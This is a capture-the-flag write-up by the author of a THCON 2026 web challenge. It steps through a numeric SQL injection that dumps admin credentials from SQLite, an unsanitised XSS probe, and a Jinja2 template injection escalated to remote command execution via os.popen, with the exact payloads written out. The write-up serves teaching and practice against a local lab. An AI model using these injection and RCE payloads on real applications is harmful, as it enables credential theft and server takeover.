+++
date = '2026-12-02T14:16:15+01:00'
draft = false 
title = 'THCON2026 - XssInTheWeb - WriteUp'
summary = '2026 THCON Web challenge writeup'
+++


Hey :D, this is my first writeup, feel free to message me if you find anything unclear. 
I developped this small challenge for the 2026 THCON CTF stay tuned.

# FLAG 1: 

## First contact : Recon

When we first get on the application, we can identify 4 endpoints.

`http://127.0.0.1:5000/` : GET parameter :  `id` can be sent through the form

![alt text](image.png)

`http://127.0.0.1:5000/login` : 

![alt text](image-1.png)

`http://127.0.0.1:5000/view-results` : 

![alt text](image-2.png)

and `http://127.0.0.1:5000/dashboard` which is not yet accessible as it redirects to login 

As this challenge is not recon oriented we do not need to dig any further yet and we can start the exploitation process. 

## The Web application behavior
After playing a little with the web app, we can see that the form on the index page does not show any output. However it sends an id parameter which will be stored on the server side and the results will be shown onthe `view-result` endpoint. (Challenge designer note : this was a small trick to make the challenge a little harder using basic sqlmap commands without making it really different from a manual exploitation PoV)

### Nominal behavior : 
**Query :**
![alt text](image-6.png)
**result :**
![alt text](image-7.png)

## Identifying the vulnerability : First exploitation point
Sending a simple malicious SQL payload `id=1'` is enough to trigger an `SQL ERROR` on the `view-result` endpoint.
![alt text](image-5.png)

If the id parameter was treated as a string sending `id=1'-- --` would result in a valid query however we get the same error. 

At this point the most convinving hypothesis is that the `id` parameter is treated as an integer. Let's confirm that by sending `id=1 OR 1=1` as a payload.



## Exploiting the SQLi 
Our goal here (according to the challenge description) is to get admin access. In order to achieve that we will try to get the database content, in order to get the administator credentials. 

**result :** 
![alt text](image-8.png)

As we can see, the whole database gets returned.
However, what we want to do is to get an access to the agent's credentials which are not among the returned fields. 

We could try an union attack. We can see that only two fields are shown after a query : Agent and Description. Both seem to be strings, lets try to add a new one "asd", "asd" by sending the following payload : 
`id=1 UNION SELECT "asd","asd"`

**result :**
![alt text](image-9.png)

The UNION attack worked, however it doesn't teach us much. As we want to retrieve data from the database itself. We could try to guess the table and columns names but that would be a little dirty. Lets try some introspection queries instead.

### getting the DBMS : 
- `id=1 UNION SELECT VERSION(),"asd"` : ERROR : not MySQL
- `id=1 UNION SELECT @@version,"asd"` : ERROR : not MariaDB
- `id=1 UNION SELECT sqlite_version(),"asd"` : Not an error : sqlite OK
![alt text](image-10.png)

### enumerating the database internal architecture
Now that we know the running dbms we can lookup the corresponding introspection queries.

It's quite easy to find lots of them on the internet, [this website](https://wiki.tcl-lang.org/page/SQLite+introspection) contains some useful payloads :

**query :**
`id=1 UNION SELECT name, "asd" FROM sqlite_master WHERE type='table'`

**result :**

![alt text](image-11.png)

we got 3 tables, let's get the corresponding column names (mostly from adminDBtable which seems to be the most critital table)

**query :**
`id=1 UNION SELECT name, "asd" FROM pragma_table_info("adminDBtable")`

**result :**

![alt text](image-12.png)

### getting the credentials from the admin database

Now that we have those informations we can query this table to get credentials.

**query :**
`id=1 UNION SELECT username, password FROM adminDBtable`

**result :**    
![alt text](image-14.png)

After login in with those informations we get the first flag : 
`THC{W1tH_eYe5_Wid3_0p3ns_WesTANd}`

# FLAG 2:

## First contact with the admin dashboard 

Once we get an access to the admin dashboard we only get access to a form that allows us to add a new agent into the database. That does not really give us any more power regarding the server.We still have to use the main page to see the database content. Maybe there was some other flaws hidden in the `view-result` page...

For the simplicity of this writeup we'll skip the `add-agent` endpoint which was mostly an hint to keep digging the interactions with the database.

## Back to recon 

Exploring the database content wouldn't get us anything useful but we could try some other payloads. Is the view-result page sanitized against XSS ? 

**payload :**
`id=1 UNION SELECT "<script>alert();</script>", password FROM adminDBtable`

**result :**

![alt text](image-15.png)

it is not... However, even a stored xss wouldn't be very useful since we already got administrator access. The only thing left to attack is the server and an XSS seems a bit unadequate since it's payload is executed on the client side.

Maybe we can get some Template injection going ? 

**payload :**
`id=1 UNION SELECT "{{7*'7'}}", password FROM adminDBtable`

**result :**

`7777777`

Jinja2 OK

*Basic way to identify the template engine from an SSTI:* 

![alt text](image-17.png)

## From SSTI to RCE 

Since we don't have much information about what's running on the server side we'll try to run some introspection payloads : 

**payload to get all classes that we have access to:**

`{{ [].__class__.mro()[-1].__subclasses__() }}`

**result :**
![alt text](image-20.png)

Among all those classes there is one that could be very useful to us which is the `os.__wrap_close` class which lives directly in the OS module so we can access its `globals` to run arbitrary commands.

### Finding the index of the critical class 

To get its index I made this small script 

```python3
def main():
    l = ["class 'type'", "class 'async_generator'",[...], "class 'colorama.winterm.WinStyle'", "class 'colorama.winterm.WinTerm'", "class 'colorama.ansitowin32.StreamWrapper'", "class 'colorama.ansitowin32.AnsiToWin32'"]
    for i in range(len(l)):
        if "os._wrap_close" in l[i]:
            print(i)




if __name__ == '__main__':
    main()
```
**returns :** 

141

With this information we know that 
`{{[].__class__.mro()[-1].__subclasses__()[141]}}`

resolves to :  `<class 'os._wrap_close'>`
lets confirm that

**payload :**
`?id=1 UNION SELECT "{{ [].__class__.mro()[-1].__subclasses__()[141] }}", password FROM adminDBtable`

**result :**

![alt text](image-21.png)

From there we can list everything inside the OS module with the following payload

**payload :**

`?id=1 UNION SELECT "{{ [].__class__.mro()[-1].__subclasses__()[141].__init__.__globals__.keys() }}", password FROM adminDBtable`

**explaination :**

\_\_globals__ is a dictionary attached to every Python defined function object. It holds a direct reference to the global namespace of the module where that function was written.

Since basically all classes implement \_\_init__,
\_\_init__.\_\_globals__ is a way to get up to the global namespace of the original module.

**result :**
```
dict_keys(['__name__', '__doc__', '__package__', '__loader__', '__spec__', '__file__', '__builtins__', 'abc', 'sys', 'st', ... 

..., 'SEEK_SET', 'SEEK_CUR', 'SEEK_END', 'makedirs', 'removedirs', 'renames', 'walk', '_walk', 'fwalk', '_fwalk', 'execl', 'execle', 'execlp', 'execlpe', 'execvp', 'execvpe', '_execvpe', 'get_exec_path', 'MutableMapping', 'Mapping', '_Environ', 'getenv', 'supports_bytes_environ', 'environb', 'getenvb', 'fsencode', 'fsdecode', 'P_WAIT', 'P_NOWAIT', 'P_NOWAITO', '_spawnvef', 'spawnv', 'spawnve', 'spawnvp', 'spawnvpe', 'spawnl', 'spawnle', 'spawnlp', 'spawnlpe', 'popen', '_wrap_close', 'fdopen', '_fspath', 'PathLike'])
```

jackpot !! here you have a large choice of function to build your RCE payload, to keep things simple we'll go with `popen`

what we want to execute is : 
 `os.popen('ls').read()`

which will translate as 

**payload :**
`id=1 UNION SELECT "{{ [].__class__.mro()[-1].__subclasses__()[141].__init__.__globals__['popen']('ls').read()}}", "asd"` 

**result :**

![alt text](image-22.png)

and we just have to cat the flag from there: 

**payload :**

`id=1 UNION SELECT "{{ [].__class__.mro()[-1].__subclasses__()[141].__init__.__globals__['popen']('cat flag.txt').read()}}", "asd"`

**result :**

![alt text](image-23.png)

# Final thought

Making this challenge was a precious experience and it lead me to dig into subjects that I would have otherwise probably overlooked like python objects internal structure. I hope it wasn't too frustrating, I really wanted to show how much information some injections vulnerability can give to an attacker. Introspection queries / payloads should always be part of your arsenal when starting a CTF, lots of guessing can be avoided this way. Always try to get as much information as possible from what you have access to. 

I can't wait to make more challenges and discover new things about cybersecurity. If you want to try and make your own challenge feel free to contact me and maybe sumbit your first challenge for the 2027 THCON_CTF. My first ever challenge was part of the 2025 THCON_CTF. (writeup comming soon I'm catching up)

For any feedback or questions my contact informations are on the main page of this website :D 